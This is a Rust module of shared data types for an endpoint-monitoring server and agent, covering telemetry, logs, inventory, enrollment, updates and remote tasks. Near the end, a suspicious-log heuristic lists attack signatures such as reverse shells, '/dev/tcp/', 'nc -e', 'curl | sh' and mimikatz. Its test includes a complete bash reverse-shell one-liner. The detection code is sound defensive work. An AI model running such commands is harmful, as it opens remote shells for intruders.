//! Shared wire types and constants used by the OpenEndpoint server and agent.
//!
//! Every timestamp is Unix epoch milliseconds (UTC) so that clients do not
//! have to agree on a timezone. Power values are Watts, throughput is bytes
//! per second, temperatures are Celsius.

use serde::{Deserialize, Serialize};
use serde_json::Value;

pub const CORE_VERSION: &str = env!("CARGO_PKG_VERSION");
pub const PROTOCOL_VERSION: u32 = 1;

/// One point-in-time telemetry sample from an agent.
#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct MetricsSample {
    /// Epoch milliseconds. If omitted the server timestamps the sample.
    #[serde(default)]
    pub ts: i64,
    pub cpu_pct: f64,
    pub mem_used: u64,
    pub mem_total: u64,
    #[serde(default)]
    pub swap_used: u64,
    #[serde(default)]
    pub swap_total: u64,
    #[serde(default)]
    pub load1: f64,
    pub cpu_temp_c: Option<f64>,
    pub gpu_temp_c: Option<f64>,
    #[serde(default)]
    pub gpu_pct: Option<f64>,
    #[serde(default)]
    pub gpu_power_w: Option<f64>,
    #[serde(default)]
    pub cpu_power_w: Option<f64>,
    #[serde(default)]
    pub system_power_w: Option<f64>,
    /// rapl | nvidia | hwmon | estimate
    #[serde(default)]
    pub power_source: Option<String>,
    #[serde(default)]
    pub net_rx_bps: f64,
    #[serde(default)]
    pub net_tx_bps: f64,
    #[serde(default)]
    pub disk_read_bps: f64,
    #[serde(default)]
    pub disk_write_bps: f64,
    #[serde(default)]
    pub disk_used: u64,
    #[serde(default)]
    pub disk_total: u64,
    #[serde(default)]
    pub uptime_s: u64,
    #[serde(default)]
    pub process_count: Option<u64>,
    /// Optional gaming telemetry, e.g. supplied by RTSS/PresentMon via a file.
    #[serde(default)]
    pub fps_avg: Option<f64>,
    #[serde(default)]
    pub fps_max: Option<f64>,
    #[serde(default)]
    pub fps_low1: Option<f64>,
    /// Optional laptop battery telemetry (charge %, health/lifespan %, cycle count, state).
    #[serde(default)]
    pub battery_pct: Option<f64>,
    #[serde(default)]
    pub battery_health_pct: Option<f64>,
    #[serde(default)]
    pub battery_cycles: Option<i32>,
    #[serde(default)]
    pub battery_state: Option<String>,
    #[serde(default)]
    pub extra: Option<Value>,
}

/// A collected system log line or security event.
#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct LogItem {
    #[serde(default)]
    pub ts: i64,
    #[serde(default = "default_source")]
    pub source: String,
    /// info | warning | error | critical | security
    #[serde(default = "default_severity")]
    pub severity: String,
    /// auth | system | application | security | defender | audit
    #[serde(default = "default_category")]
    pub category: String,
    pub message: String,
    #[serde(default)]
    pub raw: Option<String>,
    /// Stable fingerprint used for de-duplication.
    #[serde(default)]
    pub fingerprint: Option<String>,
}

fn default_source() -> String {
    "system".into()
}
fn default_severity() -> String {
    "info".into()
}
fn default_category() -> String {
    "system".into()
}

/// Hardware asset inventory snapshot reported periodically by an agent.
#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct HardwareInventory {
    /// List of network MAC entries, e.g. `{"interface":"eth0","mac":"AA:BB:CC:DD:EE:FF","ip":"10.0.0.5"}` or plain MAC strings.
    #[serde(default)]
    pub mac_addresses: Vec<Value>,
    /// Full CPU model string, e.g. `Intel Core i7-13700 (16C/24T)`.
    #[serde(default)]
    pub cpu_model: Option<String>,
    /// GPU model name(s), e.g. `NVIDIA GeForce RTX 4080` or `AMD Radeon Graphics`.
    #[serde(default)]
    pub gpu_model: Option<String>,
    /// Human-readable RAM summary, e.g. `32 GB DDR5 (2x16 GB)`.
    #[serde(default)]
    pub ram_detail: Option<String>,
    /// Physical storage drives, e.g. `{"model":"Samsung 980 PRO","kind":"M.2 NVMe","size_bytes":1000204886016}`.
    #[serde(default)]
    pub storage_drives: Vec<Value>,
    /// Connected displays, e.g. `{"name":"Dell U2723QE","port":"DP","resolution":"3840x2160"}`.
    #[serde(default)]
    pub monitors: Vec<Value>,
}

/// Batch pushed by the agent. Metrics are usually one sample per interval; the
/// server also accepts small backfills and logs in the same request.
#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct IngestRequest {
    #[serde(default)]
    pub protocol: u32,
    #[serde(default)]
    pub agent_version: String,
    #[serde(default)]
    pub hostname: String,
    #[serde(default)]
    pub os: String,
    #[serde(default)]
    pub platform: String,
    #[serde(default)]
    pub arch: String,
    #[serde(default)]
    pub metrics: Option<MetricsSample>,
    /// Buffered samples replayed after a network outage (oldest first).
    #[serde(default)]
    pub backlog: Vec<MetricsSample>,
    #[serde(default)]
    pub logs: Vec<LogItem>,
    /// Optional hardware inventory snapshot (MAC, CPU, RAM, HDD/SSD/M.2, Monitors).
    #[serde(default)]
    pub inventory: Option<HardwareInventory>,
    /// Optional update status from a previous self-update.
    #[serde(default)]
    pub update_status: Option<UpdateStatus>,
}

#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct UpdateStatus {
    pub from_version: String,
    pub to_version: String,
    pub success: bool,
    #[serde(default)]
    pub message: String,
}

#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct UpdateInfo {
    pub version: String,
    pub url: String,
    pub sha256: String,
    pub size: u64,
    #[serde(default)]
    pub mandatory: bool,
    #[serde(default)]
    pub notes: String,
}

/// Remote admin command or portal action queued by the server for the agent.
#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct AgentRemoteTask {
    pub id: String,
    pub kind: String,
    #[serde(default)]
    pub command: String,
}

/// Software deployment job queued by the server for the agent.
#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct AgentDeployTask {
    pub id: String,
    pub package_name: String,
    #[serde(default)]
    pub source_type: String,
    #[serde(default)]
    pub install_cmd: String,
    #[serde(default)]
    pub download_url: Option<String>,
    #[serde(default)]
    pub filename: String,
    #[serde(default)]
    pub sha256: String,
    #[serde(default)]
    pub silent_args: String,
}

/// Active emergency screen takeover broadcast targeting this endpoint.
#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct AgentEmergencyTask {
    pub id: String,
    pub title: String,
    pub message: String,
    #[serde(default)]
    pub severity: String,
    #[serde(default)]
    pub fullscreen: bool,
    #[serde(default)]
    pub play_sound: bool,
    #[serde(default)]
    pub lock_input: bool,
    #[serde(default)]
    pub require_ack: bool,
}

/// Result reported back by the agent after executing a remote command or software deployment.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct TaskResultRequest {
    /// "remote_action" | "deployment"
    pub kind: String,
    pub id: String,
    /// "succeeded" | "failed"
    pub status: String,
    #[serde(default)]
    pub output: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct EmergencyAckRequest {
    pub broadcast_id: String,
}

#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct LatestVersionResponse {
    pub current_latest: Option<UpdateInfo>,
}

#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct IngestResponse {
    pub ok: bool,
    pub server_time: i64,
    #[serde(default)]
    pub update: Option<UpdateInfo>,
    #[serde(default)]
    pub config: Option<AgentConfig>,
    #[serde(default)]
    pub message: String,
    #[serde(default)]
    pub pending_actions: Vec<AgentRemoteTask>,
    #[serde(default)]
    pub pending_deployments: Vec<AgentDeployTask>,
    #[serde(default)]
    pub active_emergency: Option<AgentEmergencyTask>,
}

/// Runtime configuration handed down by the server on enrollment/ingest.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AgentConfig {
    #[serde(default = "default_interval")]
    pub interval_secs: u64,
    #[serde(default = "default_log_interval")]
    pub log_interval_secs: u64,
    #[serde(default = "default_heartbeat")]
    pub heartbeat_secs: u64,
    /// Estimated package power used when hardware counters are unavailable.
    #[serde(default = "default_cpu_tdp")]
    pub cpu_tdp_w: f64,
    #[serde(default = "default_gpu_tdp")]
    pub gpu_tdp_w: f64,
    #[serde(default = "default_base")]
    pub system_base_w: f64,
    /// Optional path to a JSON FPS overlay file.
    #[serde(default)]
    pub fps_file: Option<String>,
    /// Which log sources to collect.
    #[serde(default = "default_true")]
    pub collect_security_logs: bool,
    #[serde(default = "default_true")]
    pub collect_error_logs: bool,
    #[serde(default)]
    pub log_tail_lines: u64,
}

fn default_interval() -> u64 {
    10
}
fn default_log_interval() -> u64 {
    60
}
fn default_heartbeat() -> u64 {
    30
}
fn default_cpu_tdp() -> f64 {
    125.0
}
fn default_gpu_tdp() -> f64 {
    250.0
}
fn default_base() -> f64 {
    45.0
}
fn default_true() -> bool {
    true
}

impl Default for AgentConfig {
    fn default() -> Self {
        Self {
            interval_secs: default_interval(),
            log_interval_secs: default_log_interval(),
            heartbeat_secs: default_heartbeat(),
            cpu_tdp_w: default_cpu_tdp(),
            gpu_tdp_w: default_gpu_tdp(),
            system_base_w: default_base(),
            fps_file: None,
            collect_security_logs: true,
            collect_error_logs: true,
            log_tail_lines: 400,
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct EnrollRequest {
    pub enrollment_key: String,
    pub hostname: String,
    #[serde(default)]
    pub name: String,
    pub os: String,
    pub platform: String,
    pub arch: String,
    pub version: String,
    #[serde(default)]
    pub tags: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct EnrollResponse {
    pub agent_id: String,
    pub agent_key: String,
    pub config: AgentConfig,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AgentDownload {
    pub platform: String,
    pub arch: String,
}

/// Utility: current epoch millis.
pub fn now_ms() -> i64 {
    chrono::Utc::now().timestamp_millis()
}

/// Normalise agent-supplied severity strings.
pub fn normalize_severity(s: &str) -> &'static str {
    match s.to_ascii_lowercase().as_str() {
        "critical" | "crit" | "fatal" | "alert" | "emergency" => "critical",
        "security" | "threat" => "security",
        "error" | "err" => "error",
        "warning" | "warn" => "warning",
        _ => "info",
    }
}

/// Quick heuristic used by both agent and server as a last line of defence.
pub fn looks_suspicious(message: &str) -> bool {
    let m = message.to_ascii_lowercase();
    const SIGNS: &[&str] = &[
        "reverse shell",
        "/dev/tcp/",
        "nc -e",
        "ncat -e",
        "netcat",
        "base64 -d | sh",
        "curl | sh",
        "wget | sh",
        "chmod +x /tmp",
        "chmod 777 /tmp",
        "mimikatz",
        "meterpreter",
        "cobalt strike",
        "xmrig",
        "minerd",
        "stratum+tcp",
        "monero",
        "rootkit",
        "ld_preload",
        "t1486", // ransomware technique
        "defender detected",
        "malware",
        "trojan",
        "exploit",
        "unauthorized access",
        "log cleared",
        "event log service was stopped",
        "brute force",
        "authentication failure",
        "failed password",
        "invalid user",
    ];
    SIGNS.iter().any(|s| m.contains(s))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn severity_normalisation() {
        assert_eq!(normalize_severity("WARN"), "warning");
        assert_eq!(normalize_severity("fatal"), "critical");
        assert_eq!(normalize_severity("security"), "security");
        assert_eq!(normalize_severity("nonsense"), "info");
    }

    #[test]
    fn suspicious_patterns() {
        assert!(looks_suspicious("bash -i >& /dev/tcp/1.2.3.4/4444"));
        assert!(looks_suspicious("Failed password for root"));
        assert!(!looks_suspicious("system booted normally"));
    }
}
